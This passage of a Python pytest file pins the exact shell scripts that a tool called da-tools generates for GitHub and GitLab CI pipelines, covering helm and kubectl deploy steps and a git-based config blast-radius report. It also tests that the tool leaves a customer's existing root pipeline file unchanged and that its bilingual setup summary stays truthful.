        ],
    },
    "helm": {
        # #4477: three jobs, because no one image carries da-tools, kubectl and helm.
        "split-config": [
            'err="$(mktemp)"',
            'set +e',
            'DA_LANG=en da-tools guard confd-split --config-dir "$CONFIG_DIR" --out-dir ".build/threshold-config" --namespace "$MONITORING_NS" --custom-alert-rules configmap 2>"$err"',
            'rc=$?',
            'set -e',
            'cat "$err" >&2',
            'if [ "$rc" -eq 2 ] && grep -q -F -- "unknown guard subcommand \'confd-split\'" "$err"; then',
            'echo "ERROR: DA_TOOLS_IMAGE ($DA_TOOLS_IMAGE) is too old for this deploy: its da-guard has no confd-split, so it cannot turn CONFIG_DIR into the ConfigMaps the chart mounts (issue 4477). Pin a da-tools release that includes issue 4477 in DA_TOOLS_IMAGE, or re-run da-tools init with the same da-tools version as the image." >&2',
            'exit 1',
            'fi',
            *_rules_flag_too_old("ERROR: ", " >&2"),
            'exit "$rc"',
        ],
        "apply-shards": [
            'kubectl apply --server-side --force-conflicts --dry-run=server -f ".build/threshold-config/configmaps.yaml" -f ".build/threshold-config/custom-alert-rules.yaml"',
            'kubectl apply --server-side --force-conflicts -f ".build/threshold-config/configmaps.yaml" -f ".build/threshold-config/custom-alert-rules.yaml"',
        ],
        # #4570: the chart probe runs before `apply-shards`, in its own job.
        "check-chart": [
            f'rendered="$(helm template threshold-exporter oci://ghcr.io/vencil/charts/threshold-exporter --version {_init_pins.THRESHOLD_EXPORTER_CHART_VERSION} -n "$MONITORING_NS" --set \'thresholdConfig.configMaps={{da-probe-shard}}\')" || {{',
            f'echo "ERROR: could not render chart oci://ghcr.io/vencil/charts/threshold-exporter {_init_pins.THRESHOLD_EXPORTER_CHART_VERSION} to check it mounts thresholdConfig.configMaps; see the helm error above." >&2',
            'exit 1',
            '}',
            'case "$rendered" in',
            '*da-probe-shard*) ;;',
            f'*) echo "ERROR: chart oci://ghcr.io/vencil/charts/threshold-exporter {_init_pins.THRESHOLD_EXPORTER_CHART_VERSION} does not mount thresholdConfig.configMaps, so it would deploy no tenant config. Pin a threshold-exporter chart that includes issue 4477 in the --version of the helm lines, or re-run da-tools init with a matching da-tools release." >&2',
            'exit 1 ;;',
            'esac',
        ],
        "apply": [
            f'helm upgrade --install threshold-exporter oci://ghcr.io/vencil/charts/threshold-exporter --version {_init_pins.THRESHOLD_EXPORTER_CHART_VERSION} -f "environments/prod/values.yaml" -f ".build/threshold-config/values.yaml" -n $MONITORING_NS --wait --timeout 5m',
        ],
    },
}
_EXPECTED_GL_APPLY["kustomize"]["check-chart"] = [
    *_GL_REQUIRE_RENDER,
    *(line.replace('"$MONITORING_NS"', '"$DA_RENDER_NAMESPACE"')
      for line in _EXPECTED_GL_APPLY["helm"]["check-chart"]),
]


# ⛔ `generate` is the stage whose OUTPUT is the product promise — the
# blast-radius comment a customer sees on their PR. The apply pins above were
# added because "apply is the highest-consequence text we generate"; that
# reasoning left `generate` with no WHAT-level assertion at all, and the
# asymmetry was introduced by the very commit that added them. Measured:
# deleting the entire `Config diff (blast radius)` step (10 lines) left
# the suite green — zero red. The `uses:` set pin catches "the sticky
# comment step was removed"; nothing caught "the step that produces its input
# was removed", which leaves a comment action pointing at a file nobody writes.
#
# Unlike the apply bodies this does NOT vary by deploy method (verified: the
# GitHub step list and the GitLab job set are identical across all three), so
# one pin covers the axis.
_EXPECTED_GH_GENERATE: list[str] = [
    'mkdir -p .output',
    # #1423 / #1650: read-only, no `-o`, no `/data/output`, no `--user`. The
    # previous pin carried `-o /data/output/alertmanager-routes.yaml
    # --validate` — a file `--validate` never wrote and nothing consumed —
    # and since #1650 the tool exits 2 on that combination, so the old line
    # would have turned every customer's PR red. `mkdir -p .output` stays:
    # the config-diff step below still redirects into it on the host.
    # #2900: the deployment policy, optional, from the DA_TOOLS_POLICY
    # variable (bound through the step's `env:`); unset is a notice, not a
    # failure. Behaviour is executed in tests/ops/test_generated_ci_policy.py.
    'policy_mount=()',
    'policy_args=()',
    'if [ -n "${DA_TOOLS_POLICY:-}" ]; then',
    'policy_file="$RUNNER_TEMP/da-tools-policy.yaml"',
    'printf \'%s\\n\' "$DA_TOOLS_POLICY" > "$policy_file"',
    'chmod 0644 "$policy_file"',
    'policy_mount=(-v "$policy_file:/data/policy.yaml:ro")',
    'policy_args=(--policy /data/policy.yaml)',
    'else',
    'echo "::notice::DA_TOOLS_POLICY is not set, so webhook domains were not checked against a deployment policy. See https://vencil.github.io/Dynamic-Alerting-Integrations/scenarios/gitops-ci-integration/#deployment-policy"',
    'fi',
    'docker run --rm -v "${{ github.workspace }}/${{ env.CONFIG_DIR }}:/data/conf.d:ro" "${policy_mount[@]}" ${{ env.DA_TOOLS_IMAGE }} generate-routes --config-dir /data/conf.d --validate --strict "${policy_args[@]}"',
    ': "${RUNNER_TEMP:?RUNNER_TEMP is not set; this step writes its intermediate files there}"',
    'config_dir="${CONFIG_DIR%/}"',
    'mkdir -p .output/base/"$config_dir"',
    'if ! git cat-file -e "$BASE_SHA" 2>/dev/null; then',
    'echo "::error::base commit $BASE_SHA is not in this clone, so there is nothing to compare against. Two causes: the checkout was narrowed (this workflow sets fetch-depth: 0 — check it is still there), or the base ref was rewritten and that commit no longer exists, which is what a force-push, or re-running an old job whose recorded base commit is gone, looks like."',
    'exit 1',
    'fi',
    'git ls-tree "$BASE_SHA" -- "$config_dir" > "$RUNNER_TEMP"/entry.txt',
    'kind=$(cut -d\' \' -f2 "$RUNNER_TEMP"/entry.txt)',
    'if [ -z "$kind" ]; then kind=missing; fi',
    'if [ "$kind" = tree ]; then',
    'GIT_INDEX_FILE="$RUNNER_TEMP"/base.idx git read-tree "$BASE_SHA:$config_dir"',
    'GIT_INDEX_FILE="$RUNNER_TEMP"/base.idx git checkout-index -a -f --prefix=.output/base/"$config_dir"/',
    'elif [ "$kind" = missing ]; then',
    'echo "::notice::$config_dir does not exist at $BASE_SHA; treating this as the first import, so every tenant is reported as added"',
    'else',
    'echo "::error::$config_dir at $BASE_SHA is a $kind, not a directory, so no baseline can be built from it. A kind of \'commit\' means a submodule is mounted there; \'blob\' means either a file has that name, or the path is a symlink (git records those as blobs too). Reporting any of those as a first import would hide the fault."',
    'exit 1',
    'fi',
    'if [ ! -d "${{ env.CONFIG_DIR }}" ]; then',
    'echo "::error::CONFIG_DIR is set to \'${{ env.CONFIG_DIR }}\', which does not exist in this pull request\'s head commit. Either the workflow\'s CONFIG_DIR does not match where this repository actually keeps its tenant config, or this pull request removed that directory. Refusing to compare, because mounting a path that is not there yields an empty directory and a report that says \'no changes\' on every future run."',
    'exit 1',
    'fi',
    # ADR-204: time-dependent settings read at the base commit's time.
    'at="$(git show -s --format=%cI "$BASE_SHA")" || {',
    'echo "::error::cannot read the time of base commit $BASE_SHA from this clone"',
    'exit 1',
    '}',
    'at_args=""',
    "if docker run --rm ${{ env.DA_TOOLS_IMAGE }} config-diff --help 2>/dev/null | grep -q -- '--at'; then",
    'at_args="--at $at"',
    'fi',
    'set +e',
    'docker run --rm -v "${{ github.workspace }}/.output/base/${{ env.CONFIG_DIR }}:/data/conf.d.base:ro" -v "${{ github.workspace }}/${{ env.CONFIG_DIR }}:/data/conf.d:ro" ${{ env.DA_TOOLS_IMAGE }} config-diff --old-dir /data/conf.d.base --new-dir /data/conf.d $at_args --format markdown > .output/blast-radius.md',
    'rc=$?',
    'set -e',
    'if [ "$rc" -gt 1 ]; then',
    'echo "::error::config-diff exited $rc (expected 0 or 1) — image pull, mount, or malformed config"',
    'exit "$rc"',
    'fi',
    'if [ ! -s .output/blast-radius.md ]; then',
    'echo "::error::config-diff exited $rc but produced an empty report; treating this as a failed run rather than publishing it"',
    'exit 1',
    'fi',
    # ⛔ The fallback report (#1421 face 1). Its whole purpose is to run when a
    # step ABOVE has failed, which is why it re-creates `.output` and why its
    # first branch is the only exit that leaves the real report in place: the
    # diff step refuses to publish an empty file, so "that step succeeded AND
    # the file is non-empty" is exactly the state where the report is this
    # run's own work. Everything else overwrites it with a note naming which
    # step failed — because the comment is edited in place, and leaving the
    # previous run's report standing makes a stale answer look like a current
    # one.
    'if [ "$DIFF_OUTCOME" = success ] && [ -s .output/blast-radius.md ]; then',
    'exit 0',
    'fi',
    'mkdir -p .output',
    '{',
    'echo "## Blast radius: NOT COMPUTED"',
    'echo',
    'echo "This run could not compute the tenant-config blast radius, so this comment replaces the previous run\'s report. **Nothing here says the change is safe — it says nobody measured it.**"',
    'echo',
    'echo "| step | outcome |"',
    'echo "| --- | --- |"',
    'echo "| Generate Alertmanager routes | \\`${ROUTES_OUTCOME:-did not run}\\` |"',
    'echo "| Resolve base config snapshot | \\`${SNAPSHOT_OUTCOME:-did not run}\\` |"',
    'echo "| Config diff (blast radius) | \\`${DIFF_OUTCOME:-did not run}\\` |"',
    'echo',
    'echo "Open the failing step in this run\'s log: each failure path prints an \\`::error::\\` line naming the cause (base commit missing from the clone, a submodule or symlink where the config directory should be, \\`CONFIG_DIR\\` pointing at a path this commit does not have, or the tool exiting above 1)."',
    '} > .output/blast-radius.md',
]

# ⛔ The GitLab blast-radius script, pinned line by line (issue 1444).
#
# History, because the list was EMPTY for a while and that state was itself an
# assertion: #1358 (option C, owner-approved) removed this job because the
# da-tools image had no `git`, so the baseline could never be taken and the
# report was computed against an empty directory. issue 1444 put `git` in the
# image, and the job came back with the GitHub leg's shape — base commit and
# config directory looked up separately, extraction through a scratch index
# rather than `git archive`, and config-diff's exit code handled against its
# documented contract. The differences from the GitHub pin are the platform's:
# no `docker run` (GitLab runs `script:` INSIDE the image), `ERROR:` lines on
# stderr instead of `::error::`, a git-presence check for customers still
# pinned to an older image, and the safe.directory export the non-root image
# needs to read a checkout another user made.
_EXPECTED_GL_GENERATE: list[str] = [
    'if ! command -v git >/dev/null 2>&1; then',
    'echo "ERROR: this job needs git inside the da-tools image ($DA_TOOLS_IMAGE), and that image has none. da-tools images published before issue 1444 do not carry git; pin a newer da-tools release in DA_TOOLS_IMAGE." >&2',
    'exit 1',
    'fi',
    'export GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=safe.directory GIT_CONFIG_VALUE_0="$CI_PROJECT_DIR"',
    ': "${CI_MERGE_REQUEST_DIFF_BASE_SHA:?not a merge request pipeline, so there is no base commit to compare against}"',
    'base_sha="$CI_MERGE_REQUEST_DIFF_BASE_SHA"',
    'config_dir="${CONFIG_DIR%/}"',
    'if [ ! -d "$config_dir" ]; then',
    'echo "ERROR: CONFIG_DIR is set to \'$CONFIG_DIR\', which does not exist in this merge request\'s head commit. Either CONFIG_DIR does not match where this repository keeps its tenant config, or this merge request removed that directory. Refusing to compare against a directory that is not there." >&2',
    'exit 1',
    'fi',
    'scratch="$(mktemp -d)"',
    'mkdir -p .output/base/"$config_dir"',
    'if ! git rev-parse --git-dir >/dev/null; then',
    'echo "ERROR: git cannot read the checkout in $(pwd); the line above is git\'s own reason. If it says \'dubious ownership\', the safe.directory export at the top of this job does not match this directory." >&2',
    'exit 1',
    'fi',
    'if ! git cat-file -e "$base_sha" 2>/dev/null; then',
    'echo "ERROR: base commit $base_sha is not in this clone, so there is nothing to compare against. Two causes: the clone was narrowed (this job sets GIT_DEPTH to 0; check that a project or runner setting does not override it), or the target branch was rewritten and that commit no longer exists." >&2',
    'exit 1',
    'fi',
    'git ls-tree "$base_sha" -- "$config_dir" > "$scratch"/entry.txt',
    'kind=$(cut -d\' \' -f2 "$scratch"/entry.txt)',
    'if [ -z "$kind" ]; then kind=missing; fi',
    'if [ "$kind" = tree ]; then',
    'GIT_INDEX_FILE="$scratch"/base.idx git read-tree "$base_sha:$config_dir"',
    'GIT_INDEX_FILE="$scratch"/base.idx git checkout-index -a -f --prefix=.output/base/"$config_dir"/',
    'elif [ "$kind" = missing ]; then',
    'echo "NOTE: $config_dir does not exist at $base_sha; treating this as the first import, so every tenant is reported as added"',
    'else',
    'echo "ERROR: $config_dir at $base_sha is a $kind, not a directory, so no baseline can be built from it. A kind of \'commit\' means a submodule is mounted there; \'blob\' means either a file has that name, or the path is a symlink. Reporting any of those as a first import would hide the fault." >&2',
    'exit 1',
    'fi',
    # #2900: DA_TOOLS_POLICY is a File-type variable; a non-file value is
    # refused, unset is a notice. Executed in test_generated_ci_policy.py.
    'if [ -z "${DA_TOOLS_POLICY:-}" ]; then',
    'echo "NOTICE: DA_TOOLS_POLICY is not set, so webhook domains were not checked against a deployment policy. See https://vencil.github.io/Dynamic-Alerting-Integrations/scenarios/gitops-ci-integration/#deployment-policy"',
    'set --',
    'elif [ -f "$DA_TOOLS_POLICY" ]; then',
    'set -- --policy "$DA_TOOLS_POLICY"',
    'else',
    'echo "ERROR: DA_TOOLS_POLICY is set but is not a path to a file. It must be a CI/CD variable of type File, whose value the runner turns into a file path. The usual cause is a Variable-type variable, whose value is the policy YAML itself: recreate it with type File. See https://vencil.github.io/Dynamic-Alerting-Integrations/scenarios/gitops-ci-integration/#deployment-policy" >&2',
    'exit 1',
    'fi',
    'da-tools generate-routes --config-dir "$CONFIG_DIR" --validate --strict "$@"',
    'at="$(git show -s --format=%cI "$CI_MERGE_REQUEST_DIFF_BASE_SHA")" || {',
    'echo "ERROR: cannot read the time of base commit $CI_MERGE_REQUEST_DIFF_BASE_SHA from this clone" >&2',
    'exit 1',
    '}',
    'at_args=""',
    "if da-tools config-diff --help 2>/dev/null | grep -q -- '--at'; then",
    'at_args="--at $at"',
    'fi',
    'set +e',
    'da-tools config-diff --old-dir .output/base/"${CONFIG_DIR%/}" --new-dir "$CONFIG_DIR" $at_args --format markdown > .output/blast-radius.md',
    'rc=$?',
    'set -e',
    'if [ "$rc" -gt 1 ]; then',
    'echo "ERROR: config-diff exited $rc (expected 0 or 1): a malformed config directory, or the tool itself failed" >&2',
    'exit "$rc"',
    'fi',
    'if [ ! -s .output/blast-radius.md ]; then',
    'echo "ERROR: config-diff exited $rc but produced an empty report; treating this as a failed run rather than publishing it" >&2',
    'exit 1',
    'fi',
    'cat .output/blast-radius.md',
]

# The one GitLab job allowed to shell out to git or config-diff.
_GL_BLAST_RADIUS_JOB = "blast-radius"


@pytest.mark.parametrize("ci,deploy", MATRIX)
def test_generate_stage_body_is_pinned_on_both_legs(generated, ci, deploy) -> None:
    """The stage that produces the customer-visible artifact, pinned like apply.

    Both legs carry the same shape (#1358 on GitHub, issue 1444 on GitLab):
    the base commit and the config directory looked up separately so a fault
    and a first import stop being the same outcome, the baseline extracted
    through a scratch index rather than `git archive`, and `config-diff`'s exit
    code handled against its documented contract. Each leg also pins the one
    setting outside the script that the shape depends on: `fetch-depth: 0` on
    the GitHub checkout, `GIT_DEPTH: "0"` on the GitLab job.

    ⚠️ The GitLab job was absent for a while (#1358 option C: the image had no
    `git`, so the baseline was always empty and the job went red on
    config-diff's ordinary rc=1). While it was absent THIS test pinned the
    absence and told whoever restored it to re-pin the body rather than relax
    the assertion; that is what `_EXPECTED_GL_GENERATE` now is. The
    `git`/`config-diff` ban on every OTHER GitLab job stays: `git` exists only
    in images from issue 1444 on, and only the blast-radius job checks for it.
    """
    root = generated[(ci, deploy)]

    if ci in ("github", "both"):
        wf = load_workflow(root / _GH_WORKFLOW)
        got: list[str] = []
        for step in wf["jobs"]["generate"]["steps"]:
            if "run" in step:
                got.extend(_normalized_commands(str(step["run"])))
        assert got == _EXPECTED_GH_GENERATE, (
            f"the GitHub generate body changed for --ci {ci} --deploy {deploy}.\n"
            f"  expected: {_EXPECTED_GH_GENERATE}\n  got:      {got}\n"
            "This stage produces the blast-radius comment. If the change is "
            "intended, update the pin in the same commit."
        )

        # ⛔ The pin above is built from `run:` blocks only, and the execution
        # test builds its own repository rather than running checkout — so
        # neither of them can see this line, and deleting it would be silent
        # in both. It is the other half of the baseline fix: the step's first
        # lookup fails without it, on a repository where nothing is actually
        # wrong.
        checkouts = [
            s for s in wf["jobs"]["generate"]["steps"]
            if str(s.get("uses", "")).startswith("actions/checkout")
        ]
        assert len(checkouts) == 1, (
            f"expected exactly one checkout in the generate job, got "
            f"{len(checkouts)}; the fetch-depth assertion below no longer "
            "knows which one to trust."
        )
        assert checkouts[0].get("with", {}).get("fetch-depth") == 0, (
            "the generate job's checkout must set `fetch-depth: 0`. The "
            "blast radius is computed against the PR's base commit, and the "
            "default depth-1 clone does not contain that object — the step "
            "then reports a fault on a perfectly healthy repository. "
            f"got with: {checkouts[0].get('with')!r}"
        )

        # ⛔ The pin above covers the PRODUCING side. The motivation written
        # beside it — "nothing caught 'the step that produces its input was
        # removed', which leaves a comment action pointing at a file nobody
        # writes" — is a statement about a LINK, and only one end of it was
        # fastened. Measured: repointing the commenter at
        # `.output/NOT-PRODUCED.md` left the suite green, zero red.
        #
        # Derived on both ends: the produced set comes from the redirect targets
        # in the pinned script, the consumed path from the step's own `with:`.
        # Neither is hand-copied, so they cannot drift apart quietly.
        produced = {
            m.group(1)
            for cmd in got
            if (m := re.search(r">\s*(\S+)\s*$", cmd))
        }
        for step in wf["jobs"]["generate"]["steps"]:
            path = (step.get("with") or {}).get("path")
            if path is None:
                continue
            assert str(path) in produced, (
                f"the generate job's {step.get('uses', step.get('name'))!r} "
                f"consumes {path!r}, which no step in that job writes "
                f"(produced: {sorted(produced)}). The action fails at runtime "
                "on a file that was never created — a red pipeline on every PR."
            )

    if ci in ("gitlab", "both"):
        pipe = yaml.safe_load((root / _GL_PIPELINE).read_text(encoding="utf-8"))

        assert "generate" in (pipe.get("stages") or []), (
            "the GitLab pipeline no longer declares a `generate` stage, so the "
            "blast-radius job has nowhere to run (issue 1444)."
        )
        job = pipe.get(_GL_BLAST_RADIUS_JOB)
        assert isinstance(job, dict), (
            f"the GitLab pipeline has no {_GL_BLAST_RADIUS_JOB!r} job "
            f"(jobs: {sorted(k for k, v in pipe.items() if isinstance(v, dict))})."
        )
        assert job.get("stage") == "generate", job.get("stage")

        got_gl: list[str] = []
        for line in job["script"]:
            got_gl.extend(_normalized_commands(str(line)))
        assert got_gl == _EXPECTED_GL_GENERATE, (
            f"the GitLab blast-radius body changed for --ci {ci} --deploy {deploy}.\n"
            f"  expected: {_EXPECTED_GL_GENERATE}\n  got:      {got_gl}\n"
            "If the change is intended, update the pin in the same commit."
        )
        # Shell outside `script:` would run ahead of the git check and the
        # safe.directory export, which the pin above cannot see.
        assert not any(k in job for k in ("before_script", "after_script")), (
            f"the blast-radius job grew {[k for k in ('before_script', 'after_script') if k in job]}; "
            "pin it or move it into `script:`."
        )

        # ⛔ The settings the script depends on but cannot state itself.
        # GIT_DEPTH: GitLab's default shallow clone (20 for a new project)
        # leaves the base commit out of the clone on any longer merge request,
        # and the script then fails — correctly — on a healthy repository.
        assert str((job.get("variables") or {}).get("GIT_DEPTH")) == "0", (
            "the blast-radius job must set GIT_DEPTH: \"0\"; without it the base "
            f"commit is routinely missing from the clone. got {job.get('variables')!r}"
        )
        # entrypoint: the image's ENTRYPOINT is the tool itself (issue 1408).
        assert (job.get("image") or {}).get("entrypoint") == [""], job.get("image")
        # needs: []: a lint ERROR in the validate stage must not take the
        # report away from every merge request.
        assert job.get("needs") == [], job.get("needs")
        # Merge-request pipelines only: CI_MERGE_REQUEST_DIFF_BASE_SHA exists
        # nowhere else, and the `:?` guard would fail a branch pipeline.
        rules = job.get("rules") or []
        assert rules and all(
            "merge_request_event" in str(r.get("if", "")) for r in rules
        ), f"every rule must restrict the job to merge-request pipelines: {rules!r}"
        # The report is what the job is for; `when:` stays at the default
        # `on_success` so a failed run publishes no report at all.
        arts = job.get("artifacts") or {}
        assert ".output/blast-radius.md" in (arts.get("paths") or []), arts
        assert arts.get("when", "on_success") == "on_success", arts

        # ⛔ Every OTHER job still must not shell out to git or config-diff:
        # only the blast-radius job checks that the image carries git, and a
        # customer pinned to an image from before issue 1444 has none. Every
        # key that can carry shell, not just `script:` — `_SHELL_KEYS`.
        for name, body in pipe.items():
            if name == _GL_BLAST_RADIUS_JOB or not isinstance(body, dict):
                continue
            if not any(k in body for k in _SHELL_KEYS):
                continue
            # Scalar-safe; see `_shell_text`.
            script = _shell_text(body)
            assert "config-diff" not in script, (
                f"GitLab job {name!r} runs `config-diff`; the blast radius "
                f"belongs to {_GL_BLAST_RADIUS_JOB!r}, which builds the baseline."
            )
            # ⚠️ Word boundary, not `"git "`: the join leaves no trailing
            # space on the final line.
            assert not re.search(r"\bgit\b", script), (
                f"GitLab job {name!r} shells out to git without the presence "
                "check the blast-radius job carries; images from before issue "
                "1444 have no git."
            )

        # Anti-vacuity: the loop above proves nothing if there are no jobs.
        scripted = [
            name for name, body in pipe.items()
            if isinstance(body, dict) and "script" in body
            and name != _GL_BLAST_RADIUS_JOB
        ]
        assert len(scripted) >= 3, (
            f"expected the GitLab pipeline to still carry its validate and "
            f"apply jobs, found {scripted}"
        )


def test_gitlab_root_shell_wires_the_pipeline(generated, tmp_path, capsys) -> None:
    """#1357, from the other side: this used to pin the DEFERRAL's premise.

    ⛔ Read the history, because the assertions inverted and an inverted
    assertion with the old comment above it is how a fix gets silently undone.
    The previous version of this test — `test_gitlab_deferral_premise_still_holds`
    — asserted that NO root `.gitlab-ci.yml` is created and that an existing one
    is left byte-identical, because the GitLab leg's broken `script:` body was
    being left unfixed on the premise that nothing loads it. Its own failure
    message said to fix the leg and rewrite this test "rather than deleting
    this assertion", so that is what happened: phase 1's polarity flipped,
    phase 2's did not, and both are re-argued below.

    **Phase 1 — greenfield.** `da-tools init` must write a root
    `.gitlab-ci.yml` whose body includes the generated pipeline. Not merely
    "a root file exists": the file must NAME the pipeline, because a root
    pipeline that does not include ours leaves the artifact exactly as inert
    as writing nothing did, with an existence check going green over it.

    **Phase 2 — brownfield, and its polarity is UNCHANGED on purpose.** The
    old test asserted an existing root file is left byte-identical as a
    tripwire (an append would have closed #1357 invisibly). That assertion is
    now the specification: option B says never edit a root pipeline we did not
    write. Overwriting deletes every job the customer runs; appending edits a
    document whose structure — `!reference` tags and all — this tool never
    parsed. So the same bytes-unchanged check stands, for the opposite reason,
    and what it is paired with is new: the summary must then TELL the customer
    the include, because "we left your file alone" and "your pipeline is
    wired" are only compatible if something says the missing line out loud.
    Without that pairing, `da-tools init` would meet a repo with an existing
    root pipeline — the shape it is documented as running against — and leave
    #1357 fully intact while every greenfield assertion above stayed green.
    """
    checked = 0
    for (ci, deploy), root in generated.items():
        if ci not in ("gitlab", "both"):
            continue
        checked += 1
        assert (root / _GL_PIPELINE).is_file(), (
            f"--ci {ci} --deploy {deploy} no longer writes {_GL_PIPELINE}. "
            "The pipeline moved; the include below now points at nothing."
        )
        shell = root / _GL_ROOT_SHELL
        assert shell.is_file(), (
            f"--ci {ci} --deploy {deploy} no longer writes a root "
            f"{_GL_ROOT_SHELL.as_posix()}. GitLab auto-loads that path and no "
            "other, so the generated pipeline is inert on the customer's "
            "instance — #1357, reopened."
        )
        body = shell.read_text(encoding="utf-8")
        # ⛔ Parsed, not grepped. A commented-out `#  - local: ...` line
        # contains the path and satisfies a substring test while GitLab loads
        # nothing — the same "mentions it" ≠ "reads it" gap the dead-variable
        # guard in this file was rebuilt to close.
        doc = yaml.safe_load(body)
        includes = doc.get("include") if isinstance(doc, dict) else None
        if isinstance(includes, (str, dict)):
            includes = [includes]
        locals_ = [
            (i.get("local") if isinstance(i, dict) else i)
            for i in (includes or [])
        ]
        assert _GL_PIPELINE.as_posix() in locals_, (
            f"the root {_GL_ROOT_SHELL.as_posix()} generated for --ci {ci} "
            f"--deploy {deploy} does not include {_GL_PIPELINE.as_posix()}; "
            f"its `include:` resolves to {locals_!r}. A root file that does "
            "not name the pipeline is exactly as inert as no root file."
        )

    # Anti-vacuity from an independent source: MATRIX, not the loop variable.
    # Without this, narrowing MATRIX to github-only would make the loop body
    # run zero times and this test would pass by describing nothing.
    expected = sum(1 for ci, _ in MATRIX if ci in ("gitlab", "both"))
    assert checked == expected > 0, (
        f"expected {expected} gitlab-bearing combinations from MATRIX, "
        f"examined {checked}"
    )

    # ── Phase 2 — initialise over a repository that ALREADY has a root
    # `.gitlab-ci.yml`, which is the shape `da-tools init` actually meets.
    existing = tmp_path / "preexisting-repo"
    existing.mkdir()
    root_ci = existing / _GL_ROOT_SHELL
    ORIGINAL = "stages: [build]\n\nbuild:\n  script:\n    - echo hi\n"
    root_ci.write_text(ORIGINAL, encoding="utf-8", newline="\n")

    config = {
        "ci": "gitlab",
        "deploy": "kustomize",
        "rule_packs": ["mariadb"],
        "tenants": ["db-a"],
        "namespace": "monitoring",
        "da_tools_image": "ghcr.io/vencil/da-tools:latest",
    }
    created = _init_generate.run_init(config, str(existing))

    assert (existing / _GL_PIPELINE).is_file(), (
        "initialising over an existing repo stopped writing the pipeline."
    )
    assert root_ci.read_text(encoding="utf-8") == ORIGINAL, (
        "`da-tools init` modified an existing root .gitlab-ci.yml. It must "
        "not: overwriting deletes the customer's entire pipeline, and "
        "appending edits a document this tool never parsed. Surface the "
        "`include:` in the summary instead (option B, #1357)."
    )
    assert str(root_ci) not in created, (
        "run_init reported the pre-existing root .gitlab-ci.yml as a file it "
        "created. It did not write it — a created-list entry for an untouched "
        "file overstates --force's blast radius and makes the summary lie."
    )

    # The other half of "we left your file alone": say the missing line.
    _init_summary._print_summary(created, str(existing), config)
    summary = capsys.readouterr().out
    for line in _GL_INCLUDE_SNIPPET.strip().splitlines():
        assert line.strip() in summary, (
            f"the post-init summary never prints {line.strip()!r}. The tool "
            "refused to wire the pipeline itself and then did not say how, "
            "which leaves #1357 fully intact on the brownfield path.\n"
            f"summary was:\n{summary}"
        )
    # ⛔ And it must not claim the pipeline already runs. This is the exact
    # sentence #1357 cites: the summary's last step said "Commit and push — CI
    # will automatically validate your config" unconditionally, which was false
    # for every `--ci gitlab` run.
    # ⛔ Stated as a property, because the literal it used to check is now
    # unreachable: production always interpolates a platform name, so the bare
    # "CI" fallback cannot be produced by any config `_validate_config`
    # accepts. Measured: forcing `gl_needs_manual` False made the summary say
    # "Commit and push — GitLab CI will automatically validate your config"
    # and this assertion stayed GREEN. It was also locale-vacuous — this test
    # never pins `_LANG`, so under a zh locale it could not fail at all.
    #
    # The live property: on a path where the customer still has to wire it up,
    # the closing line must not promise validation without naming that work.
    closing = [ln for ln in summary.splitlines() if "GitLab CI" in ln]
    assert closing, f"no closing platform line at all.\n{summary}"
    # Same property as the parametrized test: not the word "include" (the
    # remedy differs per path — move a file, convert a list, paste a block)
    # but the absence of an unconditional promise.
    assert not [
        ln for ln in closing
        if ("automatically validate" in ln or "會自動驗證" in ln)
        and "only" not in ln.lower() and "才會" not in ln
    ], ("the summary promises validation unconditionally while the customer "
        f"still has to wire it in.\n{summary}")


# The wiring the generator promises, read off the generator so this file cannot
# pin a snippet the tool stopped printing.
_GL_INCLUDE_SNIPPET = _init_ci_gitlab._GL_INCLUDE_SNIPPET


# ── The summary's wiring line, in both locales and on every branch ──────────
#
# ⛔ Why parametrized over language: `_print_summary` picks its strings from
# the module-level `_LANG`, which `detect_cli_lang()` sets from the
# environment at import. An assertion written only against the English text is
# vacuous whenever the suite runs under a zh locale — and zh is this
# project's primary customer language, so the unpinned half was the half that
# mattered. Every assertion below is made once per locale.
#
# ⛔ Why all four branches: the root-shell status selects both the sentence and
# the snippet SHAPE, and one of the four sentences is an all-clear. Only the
# brownfield needs-include branch was covered, so a mutation pinning
# `gl_root_written` to False — which makes a greenfield run report our OWN
# freshly-written shell as the customer's pre-existing pipeline, the exact
# confusion the production comment claims to guard against — left the whole
# suite green.
_SUMMARY_MARKERS = {
    # locale: (already-wired phrase, needs-work phrase)
    #
    # ⚠️ The needs-work marker is the WARNING glyph, not a verb. It used to be
    # "paste"/"貼入", which stopped matching the moment a fifth root-file state
    # (an `include:` that is not a list, where the instruction is "convert it",
    # not "paste this") forced neutral wording. A marker tied to one phrasing
    # grades the sentence; this one grades whether the step is flagged at all.
    'en': ("nothing to do", "⚠️"),
    'zh': ("無需額外動作", "⚠️"),
}


def test_summary_markers_cover_both_locales() -> None:
    """⛔ Anti-vacuity for the parametrize axis below.

    Deleting the 'zh' row silently removes three test cases and the suite
    stays green — which is precisely the regression the bilingual pinning was
    added to prevent.
    """
    assert set(_SUMMARY_MARKERS) == {"en", "zh"}, sorted(_SUMMARY_MARKERS)


# Every root-file shape the classifier distinguishes, and the `--ci` values
# that reach the GitLab branch at all.
#
# ⛔ This axis was `["greenfield", "wired", "needs-append"]` × `ci="gitlab"`,
# and the gaps were not cosmetic: dropping NEEDS_INCLUDE or UNPARSEABLE from
# the needs-work set, deleting the GitHub wiring line, and deleting the
# `--ci both` carve-out (which carries an eight-line comment arguing it is
# load-bearing) ALL left the suite green. NEEDS_INCLUDE is the plainest
# brownfield repo there is — a root pipeline with no `include:` key — and it
# is the shape `da-tools init` is documented as meeting.
_ROOT_SHAPES = {
    "greenfield": None,
    "wired": f"include:\n  - local: {_GL_PIPELINE.as_posix()}\n",
    "needs-append": "include:\n  - local: .gitlab-ci.d/theirs.yml\n",
    "needs-include": "stages: [build]\nbuild:\n  script: [echo hi]\n",
    "needs-convert": "include: 'templates/base.yml'\n",
    # `!reference` is the ordinary route into "did not parse". Both
    # sub-shapes matter: one already has an `include:` (the common case for a
    # pipeline sophisticated enough to use `!reference`) and must get the
    # LIST ITEM; one has none and can safely take the whole block.
    "unparseable-with-include": (
        "include:\n  - local: .gitlab-ci.d/theirs.yml\n"
        "job:\n  script:\n    - !reference [.setup, script]\n"
    ),
    "unparseable-no-include": "job:\n  script:\n    - !reference [.a, script]\n",
}



# ⛔ Both axes are load-bearing and neither could shrink noticeably.
# Demonstrated by composition: dropping `needs-convert` from the shape axis
# made "delete the worked-conversion branch entirely" invisible — and that
# branch is what stops a scalar-`include:` customer being handed a duplicate
# mapping key that deletes their SAST entries. Dropping `both` from the ci
# axis made "speak a GitLab-only manual step over the combined platform name"
